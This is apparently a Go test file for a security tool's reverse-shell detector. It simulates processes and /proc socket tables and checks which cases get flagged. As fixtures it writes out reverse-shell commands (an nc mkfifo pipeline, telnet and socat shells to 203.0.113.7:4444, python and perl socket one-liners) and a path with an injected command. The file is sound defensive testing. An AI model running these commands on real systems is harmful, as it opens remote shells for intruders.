package reverseshell

import (
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

const header = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"

// hexAddr encodes an address the way /proc/net/tcp{,6} prints it.
func hexAddr(ap string) string {
	a := netip.MustParseAddrPort(ap)
	b := a.Addr().AsSlice()
	var s strings.Builder
	for i := 0; i < len(b); i += 4 {
		fmt.Fprintf(&s, "%02X%02X%02X%02X", b[i+3], b[i+2], b[i+1], b[i])
	}
	return fmt.Sprintf("%s:%04X", s.String(), a.Port())
}

// sock is one line of a fake /proc/net file.
type sock struct {
	local, remote string
	state         string // hex: 0A LISTEN, 01 ESTABLISHED, 07 UDP unconnected
	inode         int
}

func netFile(ss ...sock) string {
	var b strings.Builder
	b.WriteString(header)
	for i, s := range ss {
		r := s.remote
		if r == "" {
			r = "0.0.0.0:0"
			if strings.Contains(s.local, "[") {
				r = "[::]:0"
			}
		}
		fmt.Fprintf(&b, "%4d: %s %s %s 00000000:00000000 00:00000000 00000000     0        0 %d 1 0000000000000000 100 0 0 10 0\n", i, hexAddr(s.local), hexAddr(r), s.state, s.inode)
	}
	return b.String()
}

func unixFile(inodes ...int) string {
	var b strings.Builder
	b.WriteString("Num       RefCount Protocol Flags    Type St Inode Path\n")
	for _, i := range inodes {
		fmt.Fprintf(&b, "0000000000000000: 00000003 00000000 00000000 0001 03 %d\n", i)
	}
	return b.String()
}

// env is a fake system with PID 1, an sshd and helpers for descriptors.
type env struct {
	t  *testing.T
	fs *checktest.FS
}

func newEnv(t *testing.T) *env {
	fs := checktest.NewFS(t)
	for p, pkg := range map[string]string{
		"/usr/bin/bash": "bash", "/usr/bin/dash": "dash", "/usr/sbin/sshd": "openssh-server", "/usr/bin/python3.11": "python3.11",
		"/usr/bin/perl": "perl-base", "/usr/bin/socat": "socat", "/usr/bin/nc.openbsd": "netcat-openbsd", "/usr/bin/cat": "coreutils",
		"/usr/sbin/in.tftpd": "tftpd-hpa", "/usr/bin/php8.2": "php8.2-cli", "/usr/bin/busybox": "busybox",
	} {
		fs.File(p, "\x7fELF "+p, 0o755).Owned(p, pkg, "")
	}
	fs.File("/etc/shells", "/bin/sh\n/usr/bin/bash\n/usr/bin/dash\n", 0o644)
	fs.Process(checktest.FakeProcess{PID: 1, Comm: "systemd", Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd"})
	fs.Process(checktest.FakeProcess{PID: 500, PPID: 1, Comm: "sshd", Cmdline: []string{"sshd: /usr/sbin/sshd -D [listener]"}, Exe: "/usr/sbin/sshd", Sockets: []uint64{1001}})
	return &env{t: t, fs: fs}
}

// fd makes descriptor n of pid a link to target ("socket:[5]", "pipe:[7]",
// "/dev/pts/0").
func (e *env) fd(pid, n int, target string) {
	e.t.Helper()
	p := filepath.Join(e.fs.ProcDir, strconv.Itoa(pid), "fd", strconv.Itoa(n))
	if err := os.Symlink(target, p); err != nil {
		e.t.Fatal(err)
	}
}

// wire makes the given descriptors of pid the socket with this inode.
func (e *env) wire(pid, inode int, fds ...int) {
	for _, n := range fds {
		e.fd(pid, n, fmt.Sprintf("socket:[%d]", inode))
	}
}

func (e *env) run() []check.Finding {
	e.t.Helper()
	return checktest.Run(e.t, Check{}, e.fs.Context())
}

func (e *env) tcp(ss ...sock) {
	e.fs.ProcFile("net/tcp", netFile(append([]sock{{"0.0.0.0:22", "", "0A", 1001}}, ss...)...))
}

func proc(pid, ppid int, exe string, argv ...string) checktest.FakeProcess {
	return checktest.FakeProcess{PID: pid, PPID: ppid, Cmdline: argv, Exe: exe}
}

func TestReverseShells(t *testing.T) {
	out := sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000}
	tests := []struct {
		name  string
		setup func(e *env)
		want  check.Severity
		about string
		none  bool
	}{
		{"bash -i to a remote port", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/bash|tcp|to|203.0.113.7:4444", false},
		{"sh with only stdin and stdout", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/dash", "sh"))
			e.wire(700, 2000, 0, 1)
			e.fd(700, 2, "/dev/null")
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/dash|tcp|to|", false},
		{"shell reading commands from the socket only", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/dash", "sh", "-s"))
			e.wire(700, 2000, 0)
			e.fd(700, 1, "/dev/null")
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/dash", false},
		{"spoofed name and command line", func(e *env) {
			e.fs.Process(checktest.FakeProcess{PID: 700, PPID: 1, Comm: "kworker/0:1", Cmdline: []string{"[kworker/0:1]"}, Exe: "/usr/bin/bash"})
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/bash", false},
		{"python -c with dup2", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/python3.11", "python3", "-c", "import socket,os,pty;..."))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/python3.11", false},
		{"perl -MSocket -e", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/perl", "perl", "-MIO::Socket", "-le", "exec ..."))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/perl", false},
		{"python with a script file is review", func(e *env) {
			e.fs.File("/opt/agent/handler.py", "print(1)\n", 0o755)
			e.fs.Process(proc(700, 1, "/usr/bin/python3.11", "python3", "-u", "-W", "ignore", "/opt/agent/handler.py"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Review, "|/opt/agent/handler.py", false},
		{"script in /tmp is suspicious", func(e *env) {
			e.fs.File("/tmp/.x/h.sh", "while read l; do eval \"$l\"; done\n", 0o755)
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "/tmp/.x/h.sh"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "|/tmp/.x/h.sh", false},
		{"script named /dev/stdin is stdin", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "/dev/stdin"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/bash|tcp|to|203.0.113.7:4444", false},
		{"IPv6", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp()
			e.fs.ProcFile("net/tcp6", netFile(sock{"[2001:db8::5]:51000", "[2001:db8::bad]:443", "01", 2000}))
		}, check.Suspicious, "tcp|to|[2001:db8::bad]:443", false},
		{"UDP", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp()
			e.fs.ProcFile("net/udp", netFile(sock{"10.0.0.5:51000", "203.0.113.7:53", "01", 2000}))
		}, check.Suspicious, "udp|to|203.0.113.7:53", false},
		{"bind shell after accept", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/dash", "sh", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(sock{"10.0.0.5:4444", "203.0.113.7:51234", "01", 2000})
		}, check.Suspicious, "stdio:/usr/bin/dash|tcp|on|4444", false},
		{"deleted shell", func(e *env) {
			e.fs.Process(proc(700, 1, "/dev/shm/bash (deleted)", "bash", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/dev/shm/bash", false},
		{"copy of bash under another name", func(e *env) {
			e.fs.Process(checktest.FakeProcess{PID: 700, PPID: 1, Cmdline: []string{"httpd-helper"}, ExeContent: "\x7fELF /usr/bin/bash"})
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:", false},
		{"unowned program is review", func(e *env) {
			e.fs.File("/usr/local/bin/agentd", "\x7fELF agentd", 0o755)
			e.fs.Process(proc(700, 1, "/usr/local/bin/agentd", "agentd"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Review, "stdio:/usr/local/bin/agentd", false},
		{"busybox called as sh", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/busybox", "sh", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/usr/bin/busybox", false},
		{"busybox under another name is still reported", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/busybox", "httpd", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Review, "stdio:/usr/bin/busybox", false},
		{"shell in a container", func(e *env) {
			p := proc(700, 1, "/bin/bash", "bash", "-i")
			p.MountNS, p.Root = checktest.ContainerMountNS, checktest.ContainerRoot
			e.fs.Process(p)
			e.fs.Namespace(1, checktest.HostMountNS, "/")
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, check.Suspicious, "stdio:/bin/bash", false},
		{"output only is review", func(e *env) {
			e.fs.File("/opt/report.sh", "date\n", 0o755)
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "/opt/report.sh"))
			e.fd(700, 0, "/dev/null")
			e.wire(700, 2000, 1)
			e.tcp(out)
		}, check.Review, "stdio:/usr/bin/bash", false},

		// Must stay silent.
		{"ssh command over unix socket pairs", func(e *env) {
			e.fs.Process(proc(700, 500, "/usr/bin/bash", "bash", "-c", "uptime"))
			e.wire(700, 3000, 0, 1)
			e.wire(700, 3001, 2)
			e.tcp(out)
			e.fs.ProcFile("net/unix", unixFile(3000, 3001))
		}, 0, "", true},
		{"socket in no table", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "-i"))
			e.wire(700, 3000, 0, 1, 2)
			e.tcp(out)
		}, 0, "", true},
		{"terminal and pipes", func(e *env) {
			e.fs.Process(checktest.FakeProcess{PID: 700, PPID: 500, Cmdline: []string{"-bash"}, Exe: "/usr/bin/bash", Sockets: []uint64{2000}})
			e.fd(700, 0, "/dev/pts/0")
			e.fd(700, 1, "/dev/pts/0")
			e.fd(700, 2, "pipe:[77]")
			e.tcp(out)
		}, 0, "", true},
		{"sshd -i from inetd", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/sbin/sshd", "sshd", "-i"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(sock{"10.0.0.5:22", "198.51.100.3:40000", "01", 2000})
		}, 0, "", true},
		{"inetd wait service with an unconnected UDP socket", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/sbin/in.tftpd", "in.tftpd", "-s", "/srv/tftp"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp()
			e.fs.ProcFile("net/udp", netFile(sock{"0.0.0.0:69", "", "07", 2000}))
		}, 0, "", true},
		{"FastCGI listener on stdin", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/php8.2", "php-cgi"))
			e.wire(700, 2000, 0)
			e.tcp(sock{"127.0.0.1:9000", "", "0A", 2000})
		}, 0, "", true},
		{"shell with an unconnected UDP socket", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "/usr/sbin/handler"))
			e.wire(700, 2000, 0, 1, 2)
			e.tcp()
			e.fs.ProcFile("net/udp", netFile(sock{"0.0.0.0:514", "", "07", 2000}))
		}, 0, "", true},
		{"packaged program that only writes to a socket", func(e *env) {
			e.fs.Process(proc(700, 1, "/usr/bin/cat", "cat", "/var/log/syslog"))
			e.fd(700, 0, "/dev/null")
			e.wire(700, 2000, 1)
			e.tcp(out)
		}, 0, "", true},
		{"unowned program in a container", func(e *env) {
			p := proc(700, 1, "/app/server", "/app/server")
			p.MountNS, p.Root = checktest.ContainerMountNS, checktest.ContainerRoot
			e.fs.Process(p)
			e.fs.Namespace(1, checktest.HostMountNS, "/")
			e.wire(700, 2000, 0, 1, 2)
			e.tcp(out)
		}, 0, "", true},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			e := newEnv(t)
			tc.setup(e)
			fs := e.run()
			if tc.none {
				if len(fs) != 0 {
					t.Fatalf("want no findings, got:\n%s", checktest.Dump(fs))
				}
				return
			}
			if len(fs) != 1 {
				t.Fatalf("want one finding, got:\n%s", checktest.Dump(fs))
			}
			f := checktest.Want(t, fs, tc.want, tc.about)
			if f.Severity != tc.want {
				t.Errorf("severity %s, want %s:\n%s", f.Severity, tc.want, checktest.Dump(fs))
			}
			if f.PID != 700 || f.Evidence["peer"] == "" || f.Evidence["local"] == "" || !strings.Contains(f.Verify, "/proc/700/fd") {
				t.Errorf("incomplete finding: %+v", f)
			}
			if strings.Contains(f.Key, "700") {
				t.Errorf("key contains the PID: %q", f.Key)
			}
		})
	}
}

func TestEvidence(t *testing.T) {
	e := newEnv(t)
	e.fs.Process(checktest.FakeProcess{PID: 700, PPID: 500, Comm: "kthreadd", Cmdline: []string{"bash", "-i"}, Exe: "/usr/bin/bash", UID: 33})
	e.wire(700, 2000, 0, 1, 2)
	e.tcp(sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000})
	f := checktest.Want(t, e.run(), check.Suspicious, "stdio:/usr/bin/bash")
	want := map[string]string{"peer": "203.0.113.7:4444", "local": "10.0.0.5:51000", "direction": "outgoing", "protocol": "tcp",
		"stdio": "descriptors 0, 1, 2", "parent": "PID 500 /usr/sbin/sshd", "uid": "33", "pids": "700", "command": "bash -i", "shown_name": `"kthreadd"`}
	for k, v := range want {
		if f.Evidence[k] != v {
			t.Errorf("evidence %s = %q, want %q", k, f.Evidence[k], v)
		}
	}
	if f.Fingerprint == "" {
		t.Error("no fingerprint")
	}
	if !strings.Contains(f.Reason, "user ID 33") {
		t.Errorf("reason: %s", f.Reason)
	}
}

// A shell and the programs it started share the connection: one finding,
// named after the shell, and the same key on the next run with other PIDs.
func TestOneFindingPerConnection(t *testing.T) {
	build := func(base int) []check.Finding {
		e := newEnv(t)
		e.fs.File("/usr/local/bin/scan", "\x7fELF scan", 0o755)
		e.fs.Process(proc(base, 1, "/usr/bin/bash", "bash", "-i"))
		e.fs.Process(proc(base+1, base, "/usr/local/bin/scan", "scan", "10.0.0.0/8"))
		e.fs.Process(proc(base+2, base, "/usr/bin/cat", "cat"))
		for pid := base; pid < base+3; pid++ {
			e.wire(pid, 2000, 0, 1, 2)
		}
		e.tcp(sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000})
		return e.run()
	}
	a, b := build(700), build(900)
	if len(a) != 1 || len(b) != 1 {
		t.Fatalf("want one finding each:\n%s\n%s", checktest.Dump(a), checktest.Dump(b))
	}
	if a[0].Severity != check.Suspicious || a[0].PID != 700 || a[0].Evidence["pids"] != "700, 701" {
		t.Errorf("finding: %+v", a[0])
	}
	if a[0].ID != b[0].ID {
		t.Errorf("ID changes between runs: %s %s", a[0].ID, b[0].ID)
	}
}

// A process that took its connection into a new network namespace
// (unshare -n) is still found: the socket is listed where it was made.
func TestSocketFromAnotherNamespace(t *testing.T) {
	e := newEnv(t)
	e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "-i"))
	e.wire(700, 2000, 0, 1, 2)
	for pid, ns := range map[int]string{1: "net:[4026531840]", 500: "net:[4026531840]", 700: "net:[4026539999]"} {
		if err := os.MkdirAll(filepath.Join(e.fs.ProcDir, strconv.Itoa(pid), "ns"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(ns, filepath.Join(e.fs.ProcDir, strconv.Itoa(pid), "ns", "net")); err != nil {
			t.Fatal(err)
		}
	}
	e.fs.ProcFile("1/net/tcp", netFile(sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000}))
	e.fs.ProcFile("500/net/tcp", netFile(sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000}))
	e.fs.ProcFile("700/net/tcp", netFile())
	checktest.Want(t, e.run(), check.Suspicious, "stdio:/usr/bin/bash|tcp|to|203.0.113.7:4444")
}

// A service's journal stream is a Unix socket made in the host's
// namespace; a service with its own network namespace must stay silent.
func TestJournalStreamInPrivateNetwork(t *testing.T) {
	e := newEnv(t)
	e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", "/usr/local/bin/job.sh"))
	e.fd(700, 0, "/dev/null")
	e.wire(700, 3000, 1, 2)
	for pid, ns := range map[int]string{1: "net:[4026531840]", 700: "net:[4026539999]"} {
		os.MkdirAll(filepath.Join(e.fs.ProcDir, strconv.Itoa(pid), "ns"), 0o755)
		os.Symlink(ns, filepath.Join(e.fs.ProcDir, strconv.Itoa(pid), "ns", "net"))
	}
	e.fs.ProcFile("1/net/tcp", netFile())
	e.fs.ProcFile("1/net/unix", unixFile(3000))
	e.fs.ProcFile("700/net/tcp", netFile())
	if fs := e.run(); len(fs) != 0 {
		t.Fatalf("want no findings:\n%s", checktest.Dump(fs))
	}
}

func TestRelays(t *testing.T) {
	conn := sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000}
	t.Run("mkfifo pipeline", func(t *testing.T) {
		// cat /tmp/f | sh -i 2>&1 | nc 203.0.113.7 4444 > /tmp/f
		e := newEnv(t)
		e.fs.Process(proc(700, 1, "/usr/bin/cat", "cat", "/tmp/f"))
		e.fs.Process(proc(701, 1, "/usr/bin/dash", "sh", "-i"))
		e.fs.Process(checktest.FakeProcess{PID: 702, PPID: 1, Cmdline: []string{"nc", "203.0.113.7", "4444"}, Exe: "/usr/bin/nc.openbsd", Sockets: []uint64{2000}})
		e.fd(700, 1, "pipe:[50]")
		e.fd(701, 0, "pipe:[50]")
		e.fd(701, 1, "pipe:[51]")
		e.fd(701, 2, "pipe:[51]")
		e.fd(702, 0, "pipe:[51]")
		e.tcp(conn)
		fs := e.run()
		f := checktest.Want(t, fs, check.Suspicious, "relay:/usr/bin/nc.openbsd|tcp|to|203.0.113.7:4444")
		if len(fs) != 1 || f.Evidence["pids"] != "702, 701" || !strings.Contains(f.Evidence["shell"], "sh -i") {
			t.Errorf("findings:\n%s", checktest.Dump(fs))
		}
	})
	t.Run("telnet pipeline", func(t *testing.T) {
		// telnet HOST PORT 0<f | sh 1>f
		e := newEnv(t)
		e.fs.File("/usr/bin/telnet", "\x7fELF", 0o755).Owned("/usr/bin/telnet", "telnet", "")
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 1, Cmdline: []string{"telnet", "203.0.113.7", "4444"}, Exe: "/usr/bin/telnet", Sockets: []uint64{2000}})
		e.fs.Process(proc(702, 1, "/usr/bin/dash", "sh"))
		e.fd(701, 1, "pipe:[51]")
		e.fd(702, 0, "pipe:[51]")
		e.tcp(conn)
		checktest.Want(t, e.run(), check.Suspicious, "relay:/usr/bin/telnet")
	})
	t.Run("socat exec with a terminal", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 1, Cmdline: []string{"socat", "TCP:203.0.113.7:4444", "EXEC:bash -li,pty,stderr,setsid"}, Exe: "/usr/bin/socat", Sockets: []uint64{2000}})
		e.fs.Process(proc(702, 701, "/usr/bin/bash", "bash", "-li"))
		e.fd(702, 0, "/dev/pts/3")
		e.fd(702, 1, "/dev/pts/3")
		e.tcp(conn)
		checktest.Want(t, e.run(), check.Suspicious, "relay:/usr/bin/socat|tcp|to|203.0.113.7:4444")
	})
	t.Run("socat system through sh -c", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 1, Cmdline: []string{"socat", "TCP:203.0.113.7:4444", "SYSTEM:bash -i"}, Exe: "/usr/bin/socat", Sockets: []uint64{2000}})
		e.fs.Process(proc(702, 701, "/usr/bin/dash", "sh", "-c", "bash -i"))
		e.fs.Process(proc(703, 702, "/usr/bin/bash", "bash", "-i"))
		e.tcp(conn)
		f := checktest.Want(t, e.run(), check.Suspicious, "relay:/usr/bin/socat")
		if !strings.Contains(f.Title, "PID 703") {
			t.Errorf("title: %s", f.Title)
		}
	})
	t.Run("socat running a fixed command is review", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 1, Cmdline: []string{"socat", "TCP:10.0.0.9:9000", "SYSTEM:tar c /srv | gzip"}, Exe: "/usr/bin/socat", Sockets: []uint64{2000}})
		e.fs.Process(proc(702, 701, "/usr/bin/dash", "sh", "-c", "tar c /srv | gzip"))
		e.tcp(conn)
		checktest.Want(t, e.run(), check.Review, "relay:/usr/bin/socat")
	})
	t.Run("handler script is silent", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 1, Cmdline: []string{"socat", "TCP-LISTEN:9200,fork", "EXEC:/usr/local/bin/health.sh"}, Exe: "/usr/bin/socat", Sockets: []uint64{2000}})
		e.fs.Process(proc(702, 701, "/usr/bin/bash", "/bin/bash", "/usr/local/bin/health.sh"))
		e.tcp(sock{"10.0.0.5:9200", "10.0.0.9:40000", "01", 2000})
		if fs := e.run(); len(fs) != 0 {
			t.Fatalf("want no findings:\n%s", checktest.Dump(fs))
		}
	})
	t.Run("netcat started from a login shell is silent", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(proc(700, 500, "/usr/bin/bash", "-bash"))
		e.fs.Process(checktest.FakeProcess{PID: 701, PPID: 700, Cmdline: []string{"nc", "example.org", "80"}, Exe: "/usr/bin/nc.openbsd", Sockets: []uint64{2000}})
		for _, pid := range []int{700, 701} {
			e.fd(pid, 0, "/dev/pts/0")
			e.fd(pid, 1, "/dev/pts/0")
		}
		e.tcp(conn)
		if fs := e.run(); len(fs) != 0 {
			t.Fatalf("want no findings:\n%s", checktest.Dump(fs))
		}
	})
	t.Run("relay without a connection is silent", func(t *testing.T) {
		e := newEnv(t)
		e.fs.Process(proc(701, 1, "/usr/bin/socat", "socat", "UNIX-LISTEN:/run/x.sock", "EXEC:bash"))
		e.fs.Process(proc(702, 701, "/usr/bin/bash", "bash"))
		e.tcp()
		if fs := e.run(); len(fs) != 0 {
			t.Fatalf("want no findings:\n%s", checktest.Dump(fs))
		}
	})
}

func TestSource(t *testing.T) {
	tests := []struct {
		interp string
		argv   string
		from   codeFrom
		script string
	}{
		{"bash", "bash", codeStdin, ""},
		{"bash", "bash -i", codeStdin, ""},
		{"bash", "bash --noprofile --norc -i", codeStdin, ""},
		{"sh", "sh -s arg", codeStdin, ""},
		{"bash", "bash -lc id", codeInline, ""},
		{"bash", "bash -o pipefail /opt/x.sh", codeScript, "/opt/x.sh"},
		{"bash", "bash --rcfile /tmp/rc -i", codeStdin, ""},
		{"bash", "bash -i /opt/x.sh", codeScript, "/opt/x.sh"},
		{"bash", "bash /proc/self/fd/0", codeStdin, ""},
		{"bash", "bash -- /dev/fd/0", codeStdin, ""},
		{"python3", "python3 -u -W ignore x.py", codeScript, "x.py"},
		{"python3", "python3 -c pass", codeInline, ""},
		{"python3", "python3 -", codeStdin, ""},
		{"perl", "perl -MIO::Socket -e 1", codeInline, ""},
		{"perl", "perl -I /opt/lib /opt/x.pl", codeScript, "/opt/x.pl"},
		{"perl", "perl -lne print", codeInline, ""},
		{"php8.2", "php -r 1", codeInline, ""},
		{"node", "node --require x app.js", codeScript, "app.js"},
		{"ruby", "ruby -rsocket -e 1", codeInline, ""},
	}
	for _, tc := range tests {
		from, script := source(tc.interp, strings.Fields(tc.argv))
		if from != tc.from || script != tc.script {
			t.Errorf("%s: got %d %q, want %d %q", tc.argv, from, script, tc.from, tc.script)
		}
	}
}

func TestNoProcessView(t *testing.T) {
	fs := checktest.NewFS(t)
	if out := checktest.Run(t, Check{}, fs.Context()); len(out) != 0 {
		t.Fatalf("findings without a process view:\n%s", checktest.Dump(out))
	}
}

// Paths an intruder chose must be quoted in the command to copy.
func TestVerifyQuoted(t *testing.T) {
	e := newEnv(t)
	evil := "/opt/a b; touch pwned/h.sh"
	e.fs.File(evil, "x\n", 0o755)
	e.fs.Process(proc(700, 1, "/usr/bin/bash", "bash", evil))
	e.wire(700, 2000, 0, 1, 2)
	e.tcp(sock{"10.0.0.5:51000", "203.0.113.7:4444", "01", 2000})
	if n := checktest.VerifyQuoted(t, e.run(), evil); n == 0 {
		t.Error("the script path is not in any verify command")
	}
}
